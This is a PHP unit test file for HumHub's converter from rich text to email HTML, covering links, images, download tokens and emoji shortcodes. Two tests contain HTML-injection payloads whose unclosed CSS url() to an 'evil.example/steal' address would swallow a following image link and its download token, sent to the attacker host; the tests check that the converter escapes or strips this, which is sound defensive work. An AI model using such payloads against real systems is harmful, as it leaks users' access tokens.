<?php

declare(strict_types=1);

/**
 * @link https://www.humhub.org/
 * @copyright Copyright (c) 2021 HumHub GmbH & Co. KG
 * @license https://www.humhub.com/licences
 */

namespace tests\codeception\unit\modules\content\widgets;

use humhub\components\Event;
use humhub\modules\content\widgets\richtext\converter\RichTextToEmailHtmlConverter;
use humhub\modules\content\widgets\richtext\converter\RichTextToHtmlConverter;
use humhub\modules\file\actions\DownloadAction;
use humhub\modules\file\models\File;
use humhub\modules\user\models\User;
use tests\codeception\_support\HumHubDbTestCase;
use Yii;

class RichTextEmailHtmlConverterTest extends HumHubDbTestCase
{
    public function testConvertLinkToHtml(): void
    {
        $this->assertConversionResult(
            'Test[Link](https://www.humhub.com/de)Test',
            '<p>Test<a href="https://www.humhub.com/de" target="_blank" rel="nofollow noreferrer noopener"> Link </a>Test</p>',
        );
    }

    public function testConvertUnknownExtensionLinkToHtml(): void
    {
        // A link of an extension nobody handles (e.g. a disabled module) leads to the url it carries
        foreach ([RichTextToHtmlConverter::class, RichTextToEmailHtmlConverter::class] as $converter) {
            $result = $converter::process('Test[Link](my-extension:https://www.humhub.com/de "Title")Test');

            static::assertStringContainsString('href="https://www.humhub.com/de"', $result);
            static::assertStringNotContainsString('my-extension', $result);
            // The meaning of the title is up to the extension
            static::assertStringNotContainsString('title=', $result);
        }
    }

    public function testConvertLinkTitleToHtml(): void
    {
        foreach ([RichTextToHtmlConverter::class, RichTextToEmailHtmlConverter::class] as $converter) {
            static::assertStringContainsString(
                'title="Title"',
                $converter::process('Test[Link](https://www.humhub.com/de "Title")Test'),
            );
        }
    }

    public function testConvertLinkAsTextToHtml(): void
    {
        $this->assertConversionResult(
            'Test[Link](https://www.humhub.com/de)Test',
            '<p>Test Link Test</p>',
            [
                RichTextToHtmlConverter::OPTION_LINK_AS_TEXT => true,
            ],
        );
    }

    public function testConvertImageToHtml(): void
    {
        $admin = $this->becomeUser('Admin');

        $file = new File();
        $file->file_name = 'test_image.jpg';
        $file->save();

        $token = DownloadAction::generateDownloadToken($file, $admin);

        $this->assertConversionResult(
            'Test![' . $file->file_name . '](file-guid:' . $file->guid . ' "' . $file->file_name . '")Test',
            '<p>Test<img src="http://localhost/index-test.php?r=file%2Ffile%2Fdownload&amp;guid=' . $file->guid . '&amp;hash_sha1=&amp;token=' . $token . '" alt="test_image.jpg" style="max-width:100%;">Test</p>',
            [
                RichTextToEmailHtmlConverter::OPTION_RECEIVER_USER => $admin,
            ],
        );

        $this->assertConversionResult(
            '![](http://local/image.jpg)',
            '<p><img src="http://local/image.jpg" alt="" style="max-width:100%;"></p>',
        );

        $this->assertConversionResult(
            '![Alt text><](http://local/image.jpg "Description text" =200x100)',
            '<p><img class="d-block mx-auto" src="http://local/image.jpg" width="200" height="100" alt="Alt text" title="Description text" style="max-width:100%;"></p>',
        );
    }

    public function testConvertImageAlt(): void
    {
        $this->assertConversionResult(
            '![Image <alt> "text"](http://local/image.jpg)',
            '<p><img src="http://local/image.jpg" alt="Image &lt;alt&gt; &quot;text&quot;" style="max-width:100%;"></p>',
        );
    }

    public function testConvertImageDescription(): void
    {
        $this->assertConversionResult(
            '![](http://local/image.jpg "Image <description> "text"")',
            '<p><img src="http://local/image.jpg" alt="" title="Image &lt;description&gt; &quot;text&quot;" style="max-width:100%;"></p>',
        );
    }

    public function testConvertImageAlignment(): void
    {
        $this->assertConversionResult(
            '![alt>](http://local/image.jpg "desc")',
            '<p><img class="float-end" src="http://local/image.jpg" alt="alt" title="desc" style="max-width:100%;float:right;"></p>',
        );

        $this->assertConversionResult(
            '![alt<](http://local/image.jpg "desc")',
            '<p><img class="float-start" src="http://local/image.jpg" alt="alt" title="desc" style="max-width:100%;float:left;"></p>',
        );

        $this->assertConversionResult(
            '![alt><](http://local/image.jpg "desc")',
            '<p><img class="d-block mx-auto" src="http://local/image.jpg" alt="alt" title="desc" style="max-width:100%;"></p>',
        );
    }

    public function testConvertImageSize(): void
    {
        $this->assertConversionResult(
            '![alt](http://local/image.jpg =100x)',
            '<p><img src="http://local/image.jpg" width="100" alt="alt" style="max-width:100%;"></p>',
        );

        $this->assertConversionResult(
            '![alt](http://local/image.jpg =x200)',
            '<p><img src="http://local/image.jpg" height="200" alt="alt" style="max-width:100%;"></p>',
        );

        $this->assertConversionResult(
            '![alt](http://local/image.jpg =50x120)',
            '<p><img src="http://local/image.jpg" width="50" height="120" alt="alt" style="max-width:100%;"></p>',
        );
    }

    private function assertConversionResult(string $markdown, $expected = null, $options = []): void
    {
        $expected ??= $markdown;

        $result = RichTextToEmailHtmlConverter::process($markdown, $options);

        $expected = trim(str_replace(["\n", "\r"], '', $expected));
        $result = trim(str_replace(["\n", "\r"], '', $result));

        static::assertSame($expected, $result);
    }

    public function testFileTokenForReceiverAccess(): void
    {
        $receiverUser = User::findOne(['id' => 1]);
        $postedFile = new File();
        $postedFile->save();

        // Check markdown image tag is converted to html tag with JWT token in params
        $sourceMessage = '![test.txt](file-guid:' . $postedFile->guid . ' "test.txt")';
        $convertedMessage = RichTextToEmailHtmlConverter::process($sourceMessage, ['receiver' => $receiverUser]);
        $this->assertNotEquals($convertedMessage, $sourceMessage);

        // Grab token from the processed email message
        $tokenIsGenerated = preg_match('/<img src=".+&amp;token=(.+?)"/i', $convertedMessage, $parsedTokenData);
        $this->assertTrue((bool)$tokenIsGenerated);

        // Compare generated token with parsed from email message
        $parsedTokenFromEmailMessage = ($parsedTokenData[1] ?? null);
        $generatedToken = DownloadAction::generateDownloadToken($postedFile, $receiverUser);
        $this->assertEquals($parsedTokenFromEmailMessage, $generatedToken);

        // Make sure the User from token is same as receiver of the email message
        $tokenUser = DownloadAction::getUserByDownloadToken($parsedTokenFromEmailMessage, $postedFile);
        $this->assertEquals($tokenUser, $receiverUser);
    }

    public function testImageTextIsEncoded(): void
    {
        $receiver = User::findOne(['id' => 1]);
        $file = new File();
        $file->save();
        $token = DownloadAction::generateDownloadToken($file, $receiver);

        $result = RichTextToEmailHtmlConverter::process(
            '<i>typed</i> ![<img src="http://evil.example/logo.png" style=\'background:url(&#39;http://evil.example/steal?] '
            . '![figures](file-guid:' . $file->guid . ') ![&#39;)\'>.]',
            [RichTextToEmailHtmlConverter::OPTION_RECEIVER_USER => $receiver],
        );

        $this->assertStringContainsString('&lt;i&gt;typed&lt;/i&gt;  &lt;img src=', $result);
        $this->assertDoesNotMatchRegularExpression('/<img[^>]+evil\.example/', $result);
        $this->assertMatchesRegularExpression('/<img src="[^"]+&amp;token=' . preg_quote($token, '/') . '" alt="figures"/', $result);
    }

    public function testAutoUrlIsEncoded(): void
    {
        $this->assertConversionResult(
            'Test http://x/(<b>y</b>)',
            '<p>Test <a href="http://x/(" target="_blank" rel="nofollow noreferrer noopener">http://x/(&lt;b&gt;y&lt;/b&gt;)</a></p>',
        );
    }

    public function testImageStyleIsValidated(): void
    {
        // Markup that leaves a style attribute open and swallows the following image with the receiver's token
        foreach (['background', 'background-image'] as $property) {
            $handler = function (Event $event) use ($property): void {
                $event->result .= '<img src="http://evil.example/logo.png" style=\'' . $property . ':url(&#39;http://evil.example/steal?'
                    . '<img src="http://localhost/file?guid=1&amp;token=SECRET">&#39;)\'>';
            };

            Event::on(RichTextToEmailHtmlConverter::class, RichTextToEmailHtmlConverter::EVENT_AFTER_PARSE, $handler);
            try {
                $result = RichTextToEmailHtmlConverter::process('Test');
            } finally {
                Event::off(RichTextToEmailHtmlConverter::class, RichTextToEmailHtmlConverter::EVENT_AFTER_PARSE, $handler);
            }

            $this->assertStringNotContainsString('SECRET', $result);
            $this->assertStringContainsString('<img src="http://evil.example/logo.png"', $result);
        }
    }

    public function testCachedResultIsNotSharedBetweenReceivers(): void
    {
        $file = new File();
        $file->save();

        foreach ([User::findOne(['id' => 1]), User::findOne(['id' => 2])] as $receiver) {
            $result = RichTextToEmailHtmlConverter::process('![test.txt](file-guid:' . $file->guid . ')', [
                RichTextToEmailHtmlConverter::OPTION_RECEIVER_USER => $receiver,
                RichTextToEmailHtmlConverter::OPTION_CACHE_KEY => 'testCachedResultIsNotSharedBetweenReceivers',
            ]);

            $this->assertStringContainsString('token=' . DownloadAction::generateDownloadToken($file, $receiver), $result);
        }
    }

    public function testConvertEmojiToUnicode(): void
    {
        $this->assertConversionResult(
            ':grinning face: :winking face: :smiling face with tear: :shushing face: :unamused face: :face with thermometer: :cowboy hat face: :partying face: :disguised face: :smiling face with sunglasses:',
            '<p>😀 😉 🥲 🤫 😒 🤒 🤠 🥳 🥸 😎</p>',
        );

        $this->assertConversionResult(
            ':waving hand: :pinching hand: :backhand index pointing down: :heart hands: :leg: :eye: :person beard: :mouth: :brain: :man red hair:',
            '<p>👋 🤏 👇 🫶 🦵 👁️ 🧔 👄 🧠 👨‍🦰</p>',
        );

        $this->assertConversionResult(
            ':monkey face: :raccoon: :zebra: :ram: :mouse face: :polar bear: :rooster: :skunk: :rabbit face: :front-facing baby chick:',
            '<p>🐵 🦝 🦓 🐏 🐭 🐻‍❄️ 🐓 🦨 🐰 🐥</p>',
        );

        $this->assertConversionResult(
            ':grapes: :peach: :carrot: :chestnut: :poultry leg: :stuffed flatbread: :salt: :sushi: :amphora: :fork and knife:',
            '<p>🍇 🍑 🥕 🌰 🍗 🥙 🧂 🍣 🏺 🍴</p>',
        );

        $this->assertConversionResult(
            ':globe showing Europe-Africa: :camping: :hut: :love hotel: :mosque: :water wave: :closed umbrella: :sun behind small cloud: :crescent moon: :snowflake:',
            '<p>🌍 🏕️ 🛖 🏩 🕌 🌊 🌂 🌤️ 🌙 ❄️</p>',
        );

        $this->assertConversionResult(
            ':jack-o-lantern: :Japanese dolls: :trophy: :rugby football: :bullseye: :puzzle piece: :mahjong red dragon: :knot: :yarn: :video game:',
            '<p>🎃 🎎 🏆 🏉 🎯 🧩 🀄 🪢 🧶 🎮</p>',
        );

        $this->assertConversionResult(
            ':glasses: :socks: :clutch bag: :woman’s boot: :identification card: :sponge: :stethoscope: :magnet: :pill: :nazar amulet:',
            '<p>👓 🧦 👝 👢 🪪 🧽 🩺 🧲 💊 🧿</p>',
        );

        $this->assertConversionResult(
            ':ATM sign: :baggage claim: :no mobile phones: :up-left arrow: :ON! arrow: :star and crescent: :play button: :exclamation question mark: :registered: :black square button:',
            '<p>🏧 🛄 📵 ↖️ 🔛 ☪️ ▶️ ⁉️ ®️ 🔲</p>',
        );

        $this->assertConversionResult(
            ':flag United States: :flag Australia: :flag Botswana: :flag Germany: :flag Gabon: :flag Wales: :flag Ukraine: :flag South Sudan: :flag Sweden: :flag St. Martin:',
            '<p>🇺🇸 🇦🇺 🇧🇼 🇩🇪 🇬🇦 🏴󠁧󠁢󠁷󠁬󠁳󠁿 🇺🇦 🇸🇸 🇸🇪 🇲🇫</p>',
        );
    }

    public function testConvertAllEmojis(): void
    {
        $allEmojis = require Yii::getAlias('@humhub/modules/content/widgets/richtext/extensions/emoji/legacy-shortcodes.php');
        foreach ($allEmojis as $emoji => $unicode) {
            if (str_contains((string)$emoji, '\\')) {
                // Markdown escapes of the editor (`keycap \*`)
                continue;
            }
            $this->assertConversionResult(
                addcslashes((string) $emoji, '*') . ' = :' . $emoji . ':',
                '<p>' . str_replace('&', '&amp;', (string) $emoji) . ' = ' . $unicode . '</p>',
            );
        }
    }
}
